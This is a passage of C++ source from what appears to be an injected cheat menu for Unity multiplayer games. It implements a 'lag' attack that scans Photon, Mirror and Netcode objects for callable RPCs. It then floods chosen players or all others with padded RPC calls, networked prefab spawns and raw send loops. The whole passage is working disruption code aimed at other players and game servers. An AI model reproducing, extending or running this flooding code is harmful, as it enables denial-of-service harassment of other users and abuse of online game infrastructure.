        strncmp(n, "Unity.Netcode", 13) == 0 || strncmp(n, "Photon", 6) == 0 ||
        strncmp(n, "ExitGames", 9) == 0 || strncmp(n, "System", 6) == 0 ||
        strncmp(n, "Mirror", 6) == 0 || strncmp(n, "TMPro", 5) == 0 ||
        strncmp(n, "Oculus", 6) == 0 || strncmp(n, "Meta", 4) == 0)
        return true;
    if (!cn) return true;
    return strcmp(cn, "MonoBehaviour") == 0 || strcmp(cn, "Behaviour") == 0 ||
           strcmp(cn, "Component") == 0 || strcmp(cn, "Object") == 0 ||
           strcmp(cn, "PhotonView") == 0 || strcmp(cn, "NetworkBehaviour") == 0;
}

enum LRpcParamKind : uint8_t {
    LP_NONE = 0,
    LP_BOOL, LP_I1, LP_U1, LP_I2, LP_U2, LP_I4, LP_U4, LP_I8, LP_U8,
    LP_R4, LP_R8, LP_CHAR, LP_STRING,
    LP_VEC2, LP_VEC3, LP_VEC4, LP_QUAT, LP_COLOR,
    LP_UNSUPPORTED
};

struct LRpcParam {
    uint8_t kind = LP_UNSUPPORTED;
    const void* cls = nullptr;
};

struct LRpcEntry {
    void* view = nullptr;
    int ownerActor = 0;
    const void* compCls = nullptr;
    const void* method = nullptr;
    std::string name;
    std::string clsName;
    uint8_t pc = 0;
    LRpcParam params[4];
    bool confirmed = false;
    bool effect = false;
    int weight = 1;
};

uint8_t LKindFromPrimitive(int k) {
    switch (k) {
        case 0x02: return LP_BOOL;
        case 0x03: return LP_CHAR;
        case 0x04: return LP_I1;
        case 0x05: return LP_U1;
        case 0x06: return LP_I2;
        case 0x07: return LP_U2;
        case 0x08: return LP_I4;
        case 0x09: return LP_U4;
        case 0x0a: return LP_I8;
        case 0x0b: return LP_U8;
        case 0x0c: return LP_R4;
        case 0x0d: return LP_R8;
        case 0x0e: return LP_STRING;
        default: return LP_UNSUPPORTED;
    }
}

LRpcParam LClassifyParam(const void* type) {
    LRpcParam out;
    TypeInfo ti = ParseType(type);
    if (ti.byref) return out;
    int k = ti.kind;
    if (k == 0x11 && ti.klass) {
        // Enum: use the underlying value__ field type. Other value types are
        // only accepted for known Unity math structs with exact layouts.
        void* vf = FindField(ti.klass, "value__");
        if (vf && api.field_get_type) {
            TypeInfo vt = ParseType(api.field_get_type(vf));
            if (vt.byref) return out;
            uint8_t pk = LKindFromPrimitive(vt.kind);
            if (pk != LP_UNSUPPORTED) out.kind = pk;
            return out;
        }
        const char* cn = LClsName(ti.klass);
        if (!cn) return out;
        if (strcmp(cn, "Vector2") == 0) { out.kind = LP_VEC2; out.cls = ti.klass; }
        else if (strcmp(cn, "Vector3") == 0) { out.kind = LP_VEC3; out.cls = ti.klass; }
        else if (strcmp(cn, "Vector4") == 0) { out.kind = LP_VEC4; out.cls = ti.klass; }
        else if (strcmp(cn, "Quaternion") == 0) { out.kind = LP_QUAT; out.cls = ti.klass; }
        else if (strcmp(cn, "Color") == 0) { out.kind = LP_COLOR; out.cls = ti.klass; }
        return out;
    }
    out.kind = LKindFromPrimitive(k);
    return out;
}

void* LBoxSystem(const char* name, const void* data) {
    if (!api.value_box || !name || !data) return nullptr;
    void* cls = FindClass("System", name);
    if (!cls) return nullptr;
    return api.value_box(cls, const_cast<void*>(data));
}

void* LBoxRpcPrimitive(uint8_t kind) {
    switch (kind) {
        case LP_BOOL: { uint8_t v = 1; return LBoxSystem("Boolean", &v); }
        case LP_I1: { int8_t v = 1; return LBoxSystem("SByte", &v); }
        case LP_U1: { uint8_t v = 1; return LBoxSystem("Byte", &v); }
        case LP_I2: { int16_t v = 1; return LBoxSystem("Int16", &v); }
        case LP_U2: { uint16_t v = 1; return LBoxSystem("UInt16", &v); }
        case LP_I4: { int32_t v = 0; return LBoxSystem("Int32", &v); }
        case LP_U4: { uint32_t v = 0; return LBoxSystem("UInt32", &v); }
        case LP_I8: { int64_t v = 0; return LBoxSystem("Int64", &v); }
        case LP_U8: { uint64_t v = 0; return LBoxSystem("UInt64", &v); }
        case LP_R4: { float v = 0.5f; return LBoxSystem("Single", &v); }
        case LP_R8: { double v = 0.5; return LBoxSystem("Double", &v); }
        case LP_CHAR: { uint16_t v = 65; return LBoxSystem("Char", &v); }
        default: return nullptr;
    }
}

bool LViewObserved(void* view, void* pvCls, std::vector<void*>& out) {
    if (!view || !pvCls) return false;
    void* coll = nullptr;
    static const char* kFields[] = {
            "observed", "ObservedComponents", "observedComponents", nullptr
    };
    for (int i = 0; kFields[i] && !coll; i++) {
        void* f = FindField(pvCls, kFields[i]);
        if (f) LReadRefField(view, f, coll);
    }
    if (!coll) {
        MethodRef g = FindMethod(pvCls, "get_ObservedComponents", {}, false);
        if (g.valid()) {
            bool ok = false;
            void* r = LInvokeGet(g, view, nullptr, &ok);
            if (ok) coll = r;
        }
    }
    if (!coll) return false;
    LPins pins;
    pins.add(coll);
    LCollectObjects(coll, out, 32);
    return !out.empty();
}

void LScanComponentRpcs(const void* view, int ownerActor, void* comp,
                        std::vector<LRpcEntry>& out, std::unordered_set<std::string>& seen,
                        int& confirmedCount, int& effectCount) {
    if (!comp || !IsPlausibleObject(comp) || out.size() >= 256) return;
    void* cls0 = LClassOf(comp);
    if (!cls0) return;
    const void* cur = cls0;
    for (int depth = 0; cur && depth < 5; depth++) {
        const char* ns = api.class_get_namespace ? api.class_get_namespace(cur) : "";
        const char* cn = LClsName(cur);
        if (!cn || LIsEngineClass(ns, cn)) break;
        std::string lcls = LLower(cn);
        if (LStarts(lcls, "<") || LContainsAny(lcls, {"serialization", "serialize", "photon"})) {
            cur = api.class_get_parent(cur);
            continue;
        }
        void* iter = nullptr;
        const void* m = nullptr;
        while ((m = api.class_get_methods(cur, &iter))) {
            if (out.size() >= 256) break;
            const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
            if (!mn || !*mn) continue;
            std::string lower = LLower(mn);
            if (LMethodNameBlocked(lower, true)) continue;
            if (LMethodDangerous(lower)) continue;
            bool confirmed = LCanCheckAttrs() && MethodHasAttribute(m, LPunRpcAttr());
            if (!confirmed) {
                if (LMethodNameBlocked(lower, false)) continue;
                bool heuristic = lower.find("rpc") != std::string::npos || LIsEffectName(lower);
                if (!heuristic) continue;
            }
            if (api.method_get_flags) {
                uint32_t iflags = 0;
                uint32_t flags = api.method_get_flags(m, &iflags);
                if (flags & 0x0010u) continue; // static
                if (flags & 0x0400u) continue; // abstract
            }
            uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 0;
            if (pc > 4) continue;
            LRpcEntry e;
            e.view = const_cast<void*>(view);
            e.ownerActor = ownerActor;
            e.compCls = cls0;
            e.method = m;
            e.name = mn;
            e.clsName = cn;
            e.pc = (uint8_t) pc;
            e.confirmed = confirmed;
            bool paramsOk = true;
            for (uint32_t i = 0; i < pc; i++) {
                const void* pt = api.method_get_param ? api.method_get_param(m, i) : nullptr;
                e.params[i] = LClassifyParam(pt);
                if (e.params[i].kind == LP_UNSUPPORTED) { paramsOk = false; break; }
            }
            if (!paramsOk) continue;
            e.effect = LIsEffectName(lower);
            int w = 1 + (confirmed ? 4 : 0) + (e.effect ? 3 : 0) +
                    (lower.find("rpc") != std::string::npos ? 1 : 0) + (pc > 0 ? 1 : 0);
            if (LContainsAny(lcls, {"rig", "avatar", "player", "cosmetic", "visual",
                                    "effect", "sound", "audio", "emote"}))
                w += 2;
            if (e.effect) w += 2;
            e.weight = w;
            std::string key = std::to_string((uintptr_t) view) + ":" +
                              std::to_string((uintptr_t) m);
            if (!seen.insert(key).second) continue;
            if (confirmed) confirmedCount++;
            if (e.effect) effectCount++;
            out.push_back(std::move(e));
        }
        cur = api.class_get_parent(cur);
    }
}

std::vector<LRpcEntry> g_rpcEntries;
bool g_rpcScanned = false;
float g_rpcNextScan = 0.f;
float g_rpcHeavyNext = 0.f;
int g_rpcLastLogged = -1;

void LRefreshRpcEntries(bool force) {
    float now = g_menu ? g_menu->realNow : 0.f;
    if (!force && g_rpcScanned && now < g_rpcNextScan) return;
    g_rpcScanned = true;
    g_rpcNextScan = now + (g_rpcEntries.empty() ? 10.f : 20.f);
    g_rpcEntries.clear();
    LDetectBackend();
    if (g_lag.backend != LB_PHOTON) {
        g_lag.rpcCount = 0;
        g_lag.rpcConfirmed = 0;
        g_lag.rpcEffect = 0;
        return;
    }
    void* pvCls = LPhotonViewClass();
    if (!pvCls) {
        g_lag.rpcCount = 0;
        g_lag.rpcConfirmed = 0;
        g_lag.rpcEffect = 0;
        return;
    }
    struct LViewRec {
        void* view = nullptr;
        int owner = 0;
        std::vector<void*> comps;
    };
    std::vector<LViewRec> vrecs;
    std::unordered_set<void*> seenViews;
    auto views = FindObjectsOfType(pvCls);
    for (void* v : views) {
        if (vrecs.size() >= 120) break;
        if (!v || !IsPlausibleObject(v) || !seenViews.insert(v).second) continue;
        LViewRec r;
        r.view = v;
        r.owner = LOwnerActorOfView(v, pvCls);
        LViewObserved(v, pvCls, r.comps);
        vrecs.push_back(std::move(r));
    }
    if (vrecs.empty()) {
        g_lag.rpcCount = 0;
        g_lag.rpcConfirmed = 0;
        g_lag.rpcEffect = 0;
        return;
    }
    std::vector<LRpcEntry> all;
    std::unordered_set<std::string> seen;
    int confirmedCount = 0, effectCount = 0;
    for (auto& vr : vrecs) {
        for (void* comp : vr.comps)
            LScanComponentRpcs(vr.view, vr.owner, comp, all, seen, confirmedCount, effectCount);
    }
    // If observed components yielded few candidates, scan every MonoBehaviour
    // attached to the PhotonView GameObjects (PUN RPC lookup also finds methods
    // on non-observed components of the same GameObject). Throttled separately
    // so this full-scene walk does not itself cause local hitches.
    if (all.size() < 12 && cBehaviour && (force || now >= g_rpcHeavyNext)) {
        g_rpcHeavyNext = now + 60.f;
        std::unordered_map<void*, std::vector<void*>> byGo;
        auto behaviours = FindObjectsOfType(cBehaviour);
        int lim = (int) behaviours.size();
        if (lim > 6000) lim = 6000;
        for (int i = 0; i < lim; i++) {
            void* b = behaviours[i];
            if (!b || !IsPlausibleObject(b) || !IsAlive(b)) continue;
            void* go = CompGameObject(b);
            if (!go || !IsPlausibleObject(go)) continue;
            auto& vec = byGo[go];
            if (vec.size() < 28) vec.push_back(b);
        }
        for (auto& vr : vrecs) {
            void* go = CompGameObject(vr.view);
            if (!go) continue;
            auto it = byGo.find(go);
            if (it == byGo.end()) continue;
            for (void* comp : it->second) {
                if (vr.comps.size() >= 32) break;
                if (std::find(vr.comps.begin(), vr.comps.end(), comp) != vr.comps.end()) continue;
                vr.comps.push_back(comp);
                LScanComponentRpcs(vr.view, vr.owner, comp, all, seen, confirmedCount, effectCount);
            }
        }
    }
    if (confirmedCount > 0) {
        all.erase(std::remove_if(all.begin(), all.end(),
                                 [](const LRpcEntry& e) { return !e.confirmed; }),
                  all.end());
    }
    std::stable_sort(all.begin(), all.end(), [](const LRpcEntry& a, const LRpcEntry& b) {
        return a.weight > b.weight;
    });
    if (all.size() > 192) all.resize(192);
    int eff = 0, conf = 0;
    for (auto& e : all) {
        if (e.confirmed) conf++;
        if (e.effect) eff++;
    }
    g_rpcEntries = std::move(all);
    g_lag.rpcCount = (int) g_rpcEntries.size();
    g_lag.rpcConfirmed = conf;
    g_lag.rpcEffect = eff;
    if (force || g_rpcLastLogged != g_lag.rpcCount) {
        g_rpcLastLogged = g_lag.rpcCount;
        std::string sample;
        for (size_t i = 0; i < g_rpcEntries.size() && i < 6; i++) {
            if (i) sample += ",";
            sample += g_rpcEntries[i].name;
        }
        Log("lag game rpc scan: views=%zu entries=%d confirmed=%d effect=%d samples=%s "
            "attrApi=%d punAttr=%d",
            vrecs.size(), g_lag.rpcCount, conf, eff,
            sample.empty() ? "-" : sample.c_str(),
            (api.custom_attrs_from_method && api.custom_attrs_has_attr) ? 1 : 0,
            LPunRpcAttr() ? 1 : 0);
    }
}

bool LTargetPosForActors(const std::vector<int>& actors, Vector3& out) {
    out = Vector3(0, 0, 0);
    std::vector<LagPos> pos;
    LCollectPositions(pos);
    for (auto& p : pos) {
        for (int a : actors) {
            if (a > 0 && p.actor == a) {
                out = p.pos;
                return true;
            }
        }
    }
    if (!g_menu) return false;
    Vector3 origin = g_menu->PlayerPos();
    Vector3 fwd = (g_menu->camT && IsAlive(g_menu->camT))
                          ? GetForward(g_menu->camT)
                          : Vector3(0, 0, 1);
    out = origin + fwd * 2.5f;
    return false;
}

bool LGameRpcBatch(const std::vector<int>& actors, const std::vector<void*>& players,
                   int count, bool heavy, int& sent) {
    sent = 0;
    LDetectBackend();
    if (g_lag.backend != LB_PHOTON) {
        g_lag.lastError = "game RPC storm needs Photon";
        return false;
    }
    LRefreshRpcEntries(false);
    if (g_rpcEntries.empty()) {
        g_lag.lastError = "no game RPCs found (use Scan Game RPCs)";
        return false;
    }
    void* pvCls = LPhotonViewClass();
    void* playerCls = LPhotonPlayerClass();
    if (!pvCls) {
        g_lag.lastError = "PhotonView missing";
        return false;
    }
    MethodRef mPlayer;
    if (playerCls) mPlayer = LFindRpcOverload(pvCls, playerCls);
    void* rpcTargetCls = LFindClassByNameInMethod(pvCls, "RPC", "RpcTarget");
    MethodRef mOthers = rpcTargetCls ? LFindRpcOverload(pvCls, rpcTargetCls) : MethodRef{};
    if (!mPlayer.valid() && !mOthers.valid()) {
        g_lag.lastError = "PhotonView.RPC overload missing";
        return false;
    }
    void* cObject = FindClass("System", "Object");
    if (!cObject || !api.array_new) {
        g_lag.lastError = "object[] unavailable";
        return false;
    }
    int targetActor = actors.size() == 1 ? actors[0] : 0;
    bool targeted = g_lag.targetMode != LT_ALL && !players.empty() && mPlayer.valid();
    std::vector<const LRpcEntry*> pool;
    if (heavy) {
        for (auto& e : g_rpcEntries) if (e.effect) pool.push_back(&e);
    }
    if (pool.empty()) {
        for (auto& e : g_rpcEntries) pool.push_back(&e);
    }
    std::vector<const LRpcEntry*> cands;
    if (targetActor > 0) {
        for (auto* e : pool) if (e->ownerActor == targetActor) cands.push_back(e);
        for (auto* e : pool) if (e->ownerActor != targetActor) cands.push_back(e);
    } else {
        cands = pool;
    }
    if (cands.empty()) {
        g_lag.lastError = "no usable game RPCs";
        return false;
    }
    bool haveLivePlayer = false;
    for (void* pl : players) if (pl && IsPlausibleObject(pl)) { haveLivePlayer = true; break; }
    if (targeted && !haveLivePlayer) targeted = false;

    Vector3 tpos{};
    bool hasTpos = targetActor > 0 && LTargetPosForActors(actors, tpos);
    std::string pad((size_t) PayloadBytes(), 'x');
    std::string shortStr = "1";
    LPins pins;
    std::unordered_map<const LRpcEntry*, void*> argsCache;
    std::unordered_map<const LRpcEntry*, void*> nameCache;
    std::unordered_map<const LRpcEntry*, int> failCount;

    auto buildArgs = [&](const LRpcEntry& e) -> void* {
        void* arr = api.array_new(cObject, e.pc);
        if (!arr) return nullptr;
        pins.add(arr);
        for (uint8_t i = 0; i < e.pc; i++) {
            const LRpcParam& p = e.params[i];
            void* val = nullptr;
            switch (p.kind) {
                case LP_STRING: {
                    const std::string& s = heavy ? pad : shortStr;
                    val = NewStringRaw(s.c_str());
                    break;
                }
                case LP_VEC2: {
                    struct LVec2 { float x = 0.f, y = 0.f; };
                    LVec2 v;
                    if (api.value_box && p.cls) val = api.value_box(const_cast<void*>(p.cls), &v);
                    break;
                }
                case LP_VEC3: {
                    Vector3 v = hasTpos ? tpos : Vector3(0, 0, 0);
                    if (api.value_box && p.cls) val = api.value_box(const_cast<void*>(p.cls), &v);
                    break;
                }
                case LP_VEC4: {
                    struct LVec4 { float x = 0.f, y = 0.f, z = 0.f, w = 0.f; };
                    LVec4 v;
                    if (api.value_box && p.cls) val = api.value_box(const_cast<void*>(p.cls), &v);
                    break;
                }
                case LP_QUAT: {
                    Quaternion q = Identity();
                    if (api.value_box && p.cls) val = api.value_box(const_cast<void*>(p.cls), &q);
                    break;
                }
                case LP_COLOR: {
                    Color c(1.f, 1.f, 1.f, 1.f);
                    if (api.value_box && p.cls) val = api.value_box(const_cast<void*>(p.cls), &c);
                    break;
                }
                default:
                    val = LBoxRpcPrimitive(p.kind);
                    break;
            }
            if (!val) return nullptr;
            ArrayData(arr)[i] = val;
        }
        return arr;
    };

    int iterations = count;
    if (iterations < 1) iterations = 1;
    if (iterations > 300) iterations = 300;
    int failures = 0;
    size_t idx = 0;
    size_t skippedEntries = 0;
    for (int it = 0; it < iterations && sent < 600; it++) {
        if (cands.empty()) break;
        const LRpcEntry* e = cands[idx % cands.size()];
        idx++;
        int fc = failCount[e];
        if (fc >= 3) {
            if (++skippedEntries > cands.size() * 4) break;
            // advance until a non-failing entry is found
            bool found = false;
            for (size_t k = 0; k < cands.size(); k++) {
                const LRpcEntry* c = cands[(idx + k) % cands.size()];
                if (failCount[c] < 3) {
                    e = c;
                    idx += k + 1;
                    found = true;
                    break;
                }
            }
            if (!found) break;
            fc = failCount[e];
        }
        void* view = e->view;
        if (!view || !IsPlausibleObject(view) || !IsAlive(view)) continue;
        void* args = nullptr;
        auto ait = argsCache.find(e);
        if (ait != argsCache.end()) args = ait->second;
        else {
            args = buildArgs(*e);
            argsCache[e] = args;
        }
        if (!args) { failCount[e]++; continue; }
        void* nameStr = nullptr;
        auto nit = nameCache.find(e);
        if (nit != nameCache.end()) nameStr = nit->second;
        else {
            nameStr = pins.add(NewStringRaw(e->name.c_str()));
            nameCache[e] = nameStr;
        }
        if (!nameStr) { failCount[e]++; continue; }
        bool anyOk = false, anyExc = false;
        if (targeted) {
            for (void* pl : players) {
                if (!pl || !IsPlausibleObject(pl)) continue;
                void* p[3] = {nameStr, pl, args};
                void* exc = nullptr;
                api.runtime_invoke(mPlayer.info, view, p, &exc);
                if (exc) anyExc = true;
                else { anyOk = true; sent++; }
                if (sent >= 600) break;
            }
        } else if (mOthers.valid()) {
            int32_t rpcOthers = 1; // RpcTarget.Others
            void* p[3] = {nameStr, &rpcOthers, args};
            void* exc = nullptr;
            api.runtime_invoke(mOthers.info, view, p, &exc);
            if (exc) anyExc = true;
            else { anyOk = true; sent++; }
        } else if (mPlayer.valid() && !players.empty()) {
            for (void* pl : players) {
                if (!pl || !IsPlausibleObject(pl)) continue;
                void* p[3] = {nameStr, pl, args};
                void* exc = nullptr;
                api.runtime_invoke(mPlayer.info, view, p, &exc);
                if (exc) anyExc = true;
                else { anyOk = true; sent++; }
                if (sent >= 600) break;
            }
        } else {
            break;
        }
        if (anyOk) {
            failCount[e] = 0;
            g_lag.seq++;
        } else if (anyExc) {
            failures++;
            failCount[e] = fc + 1;
            if (failures >= 24 && sent == 0) break;
        }
    }
    if (sent > 0) g_lag.lastError.clear();
    else if (failures > 0) g_lag.lastError = "game RPC rejected";
    else if (targeted && !players.empty()) g_lag.lastError = "target player unavailable";
    else g_lag.lastError = "game RPC views gone";
    return sent > 0;
}

bool LGamePrefabBatch(const std::vector<int>& actors, const std::vector<void*>& players,
                      int count, int& sent) {
    (void) players;
    sent = 0;
    if (!g_menu) return false;
    LDetectBackend();
    if (g_lag.backend != LB_PHOTON) {
        g_lag.lastError = "game prefab storm needs Photon";
        return false;
    }
    if (!LPhotonInRoom()) {
        g_lag.lastError = "not in a Photon room";
        return false;
    }
    if (g_lag.prefabCount < 0) g_lag.prefabCount = g_menu->NetSpawnLagCandidates();
    if (g_lag.prefabCount <= 0) {
        g_lag.lastError = "no safe networked prefabs found";
        return false;
    }
    int n = count;
    if (n < 1) n = 1;
    if (n > 12) n = 12;
    int maxActive = 20 + (int) (g_lag.intensity * 1.5f);
    if (maxActive < 16) maxActive = 16;
    if (maxActive > 96) maxActive = 96;
    Vector3 pos;
    LTargetPosForActors(actors, pos);
    int spawned = g_menu->NetSpawnLagStorm(pos, n, maxActive);
    g_lag.prefabStormUsed = true;
    sent = spawned;
    if (sent > 0) g_lag.lastError.clear();
    else g_lag.lastError = "prefab Instantiate failed (pool empty or rejected)";
    return sent > 0;
}

bool LPhotonRpcBatch(const std::vector<int>& actors, const std::vector<void*>& players,
                     int count, int& sent) {
    sent = 0;
    void* pvCls = LPhotonViewClass();
    if (!pvCls) {
        g_lag.lastError = "PhotonView missing";
        return false;
    }
    LPins pins;
    auto views = FindObjectsOfType(pvCls);
    void* view = nullptr;
    for (void* v : views) {
        if (v && IsAlive(v)) { view = v; break; }
    }
    if (!view) {
        g_lag.lastError = "no PhotonView in scene";
        return false;
    }
    pins.add(view);
    void* playerCls = LPhotonPlayerClass();
    if (!playerCls) {
        g_lag.lastError = "Photon Player class missing";
        return false;
    }
    void* rpcTargetCls = LFindClassByNameInMethod(pvCls, "RPC", "RpcTarget");
    MethodRef mPlayer = LFindRpcOverload(pvCls, playerCls);
    MethodRef mOthers = rpcTargetCls ? LFindRpcOverload(pvCls, rpcTargetCls) : MethodRef{};
    if (!mPlayer.valid() && !mOthers.valid()) {
        g_lag.lastError = "PhotonView.RPC overload missing";
        return false;
    }
    void* cObject = FindClass("System", "Object");
    if (!cObject || !api.array_new) {
        g_lag.lastError = "object[] unavailable";
        return false;
    }
    int payloadLen = PayloadBytes();
    std::string pad((size_t) payloadLen, 'x');
    void* nameStr = pins.str("RPC_Ping");
    void* padStr = pins.str(pad.c_str());
    void* objArr = api.array_new(cObject, 3);
    if (!nameStr || !objArr) {
        g_lag.lastError = "RPC payload alloc failed";
        return false;
    }
    pins.add(objArr);
    void** arrData = ArrayData(objArr);
    arrData[0] = padStr;
    arrData[1] = pins.boxInt(g_lag.seq);
    arrData[2] = pins.boxFloat(g_menu ? g_menu->realNow : 0.f);

    int failures = 0;
    for (int i = 0; i < count; i++) {
        g_lag.seq++;
        bool usePlayer = mPlayer.valid() && !players.empty();
        if (usePlayer) {
            for (void* pl : players) {
                if (!pl) continue;
                void* p[3] = {nameStr, pl, objArr};
                void* exc = nullptr;
                api.runtime_invoke(mPlayer.info, view, p, &exc);
                if (exc) failures++;
                else sent++;
                if (failures >= 3) break;
            }
        } else if (mOthers.valid()) {
            int32_t rpcOthers = 1; // RpcTarget.Others
            void* p[3] = {nameStr, &rpcOthers, objArr};
            void* exc = nullptr;
            api.runtime_invoke(mOthers.info, view, p, &exc);
            if (exc) failures++;
            else sent++;
        } else {
            break;
        }
        if (failures >= 3) break;
        if (sent > 600) break;
    }
    if (sent > 0) g_lag.lastError.clear();
    else if (failures > 0) g_lag.lastError = "RPC storm rejected";
    return sent > 0;
}

// ---------------------------------------------------------------------------
// Mirror
// ---------------------------------------------------------------------------
void* LMirrorConnection() {
    void* cls = LMirrorClientClass();
    if (!cls) return nullptr;
    MethodRef m = FindMethod(cls, "get_connection", {}, false);
    bool ok = false;
    void* c = LInvokeGet(m, nullptr, nullptr, &ok);
    if (ok && c) return c;
    void* f = FindField(cls, "connection");
    if (f) {
        void* v = nullptr;
        if (GetStaticFieldRaw(f, &v, sizeof(v))) return v;
    }
    return nullptr;
}

bool LMirrorSendBatch(int count, int& sent) {
    sent = 0;
    void* conn = LMirrorConnection();
    if (!conn) {
        g_lag.lastError = "Mirror connection unavailable";
        return false;
    }
    void* cls = LClassOf(conn);
    if (!cls) {
        g_lag.lastError = "Mirror connection class unknown";
        return false;
    }
    MethodRef send;
    int style = 0; // 0 byte[], 1 ArraySegment<byte>
    const void* cur = cls;
    for (int depth = 0; cur && depth < 8 && !send.valid(); depth++) {
        void* iter = nullptr;
        const void* m = nullptr;
        while ((m = api.class_get_methods(cur, &iter))) {
            const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
            if (!mn || strcmp(mn, "Send") != 0) continue;
            uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 0;
            if (pc < 1 || pc > 2) continue;
            TypeInfo ti = ParseType(api.method_get_param(m, 0));
            if (ti.kind == 0x1d) {
                style = 0;
            } else if (ti.kind == 0x11) {
                const char* cn = (ti.klass && api.class_get_name) ? api.class_get_name(ti.klass) : nullptr;
                if (!cn || strstr(cn, "ArraySegment") == nullptr) continue;
                style = 1;
            } else {
                continue;
            }
            MethodRef cand = LMakeMethod(cur, m, "Send");
            if (!cand.valid()) continue;
            send = cand;
            break;
        }
        cur = api.class_get_parent(cur);
    }
    if (!send.valid()) {
        g_lag.lastError = "Mirror Send method missing";
        return false;
    }
    int payloadLen = PayloadBytes();
    LPins pins;
    if (style == 0) {
        void* cByte = FindClass("System", "Byte");
        if (!cByte || !api.array_new) {
            g_lag.lastError = "byte[] unavailable";
            return false;
        }
        void* arr = api.array_new(cByte, (size_t) payloadLen);
        if (!arr) {
            g_lag.lastError = "byte[] alloc failed";
            return false;
        }
        pins.add(arr);
        uint8_t* data = reinterpret_cast<uint8_t*>(ArrayData(arr));
        for (int i = 0; i < payloadLen; i++) data[i] = (uint8_t) (i * 31 + g_lag.seq);
        int32_t channel = 0;
        for (int i = 0; i < count; i++) {
            void* p[2] = {arr, &channel};
            void* exc = nullptr;
            api.runtime_invoke(send.info, conn, p, &exc);
            if (exc) break;
            sent++;
        }
    } else {
        void* cByte = FindClass("System", "Byte");
        if (!cByte || !api.array_new) {
            g_lag.lastError = "byte[] unavailable";
            return false;
        }
        void* arr = api.array_new(cByte, (size_t) payloadLen);
        if (!arr) {
            g_lag.lastError = "byte[] alloc failed";
            return false;
        }
        pins.add(arr);
        uint8_t* data = reinterpret_cast<uint8_t*>(ArrayData(arr));
        for (int i = 0; i < payloadLen; i++) data[i] = (uint8_t) (i * 17 + g_lag.seq);
        struct Seg { void* array; int32_t offset; int32_t count; int32_t pad; };
        Seg seg{arr, 0, payloadLen, 0};
        int32_t channel = 0;
        for (int i = 0; i < count; i++) {
            void* p[2] = {&seg, &channel};
            void* exc = nullptr;
            api.runtime_invoke(send.info, conn, p, &exc);
            if (exc) break;
            sent++;
        }
    }
    if (sent > 0) g_lag.lastError.clear();
    else g_lag.lastError = "Mirror Send rejected";
    return sent > 0;
}

// ---------------------------------------------------------------------------
// Unity Netcode for GameObjects
// ---------------------------------------------------------------------------
bool LNgoRpcBatch(int count, int& sent) {
    sent = 0;
    void* nbCls = LNgoClass("NetworkBehaviour");
    if (!nbCls) {
        g_lag.lastError = "NetworkBehaviour missing";
        return false;
    }
    LPins pins;
    auto comps = FindObjectsOfType(nbCls);
    int classesChecked = 0;
    for (void* comp : comps) {
        if (!comp || !IsAlive(comp)) continue;
        void* cls = LClassOf(comp);
        if (!cls) continue;
        if (++classesChecked > 24) break;
        const void* cur = cls;
        for (int depth = 0; cur && depth < 6; depth++) {
            void* iter = nullptr;
            const void* m = nullptr;
            while ((m = api.class_get_methods(cur, &iter))) {
                const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
                if (!mn || !*mn) continue;
                std::string lower;
                lower.reserve(strlen(mn));
                for (const char* c = mn; *c; c++) lower.push_back((char) std::tolower((unsigned char) *c));
                if (lower.find("rpc") == std::string::npos) continue;
                if (lower.find("disconnect") != std::string::npos ||
                    lower.find("kick") != std::string::npos ||
                    lower.find("destroy") != std::string::npos ||
                    lower.find("despawn") != std::string::npos ||
                    lower.find("shutdown") != std::string::npos ||
                    lower.find("quit") != std::string::npos ||
                    lower.find("leave") != std::string::npos) continue;
                uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 1;
                if (pc != 0) continue;
                MethodRef mr = LMakeMethod(cur, m, mn);
                if (!mr.valid()) continue;
                for (int k = 0; k < count && sent < 500; k++) {
                    void* exc = nullptr;
                    api.runtime_invoke(mr.info, comp, nullptr, &exc);
                    if (exc) break;
                    sent++;
                }
                if (sent > 0) goto done;
            }
            cur = api.class_get_parent(cur);
        }
    }
done:
    if (sent > 0) g_lag.lastError.clear();
    else g_lag.lastError = "no callable NetworkBehaviour RPC";
    return sent > 0;
}

// ---------------------------------------------------------------------------
// generic fallback
// ---------------------------------------------------------------------------
bool LGenericBatch(const std::vector<int>& actors, const std::vector<void*>& players,
                   int count, int& sent) {
    sent = 0;
    LDetectBackend();
    if (g_lag.backend == LB_PHOTON) return LPhotonEventBatch(actors, count, sent);
    if (g_lag.backend == LB_MIRROR) return LMirrorSendBatch(count, sent);
    if (g_lag.backend == LB_NETCODE) return LNgoRpcBatch(count, sent);
    void* rtCls = FindClass("Svyaz", "Realtime");
    if (rtCls) {
        for (void* inst : FindObjectsOfType(rtCls)) {
            if (!inst || !IsAlive(inst)) continue;
            void* cls = LClassOf(inst);
            const void* cur = cls;
            for (int depth = 0; cur && depth < 6; depth++) {
                void* iter = nullptr;
                const void* m = nullptr;
                while ((m = api.class_get_methods(cur, &iter))) {
                    const char* mn = api.method_get_name ? api.method_get_name(m) : nullptr;
                    if (!mn || !*mn) continue;
                    std::string lower;
                    for (const char* c = mn; *c; c++) lower.push_back((char) std::tolower((unsigned char) *c));
                    if (lower.find("send") == std::string::npos &&
                        lower.find("flush") == std::string::npos &&
                        lower.find("sync") == std::string::npos) continue;
                    if (lower.find("disconnect") != std::string::npos ||
                        lower.find("kick") != std::string::npos ||
                        lower.find("destroy") != std::string::npos ||
                        lower.find("shutdown") != std::string::npos ||
                        lower.find("quit") != std::string::npos ||
                        lower.find("leave") != std::string::npos) continue;
                    uint32_t pc = api.method_get_param_count ? api.method_get_param_count(m) : 1;
                    if (pc != 0) continue;
                    MethodRef mr = LMakeMethod(cur, m, mn);
                    if (!mr.valid()) continue;
                    for (int k = 0; k < count && sent < 500; k++) {
                        void* exc = nullptr;
                        api.runtime_invoke(mr.info, inst, nullptr, &exc);
                        if (exc) break;
                        sent++;
                    }
                    if (sent > 0) return true;
                }
                cur = api.class_get_parent(cur);
            }
        }
    }
    g_lag.lastError = "generic transport has no callable send method";
    return false;
}

// ---------------------------------------------------------------------------
// dispatcher
// ---------------------------------------------------------------------------
bool LSendBatch(int count, int& sent) {
    sent = 0;
    LDetectBackend();
    std::vector<int> actors;
    std::vector<void*> players;
    LResolveTargets(actors, players);
    g_lag.lastActors = actors;
    g_lag.lastPlayers = players;

    int method = g_lag.method;
    if (method < 0 || method >= kMethodCount) method = LM_AUTO;
    bool ok = false;
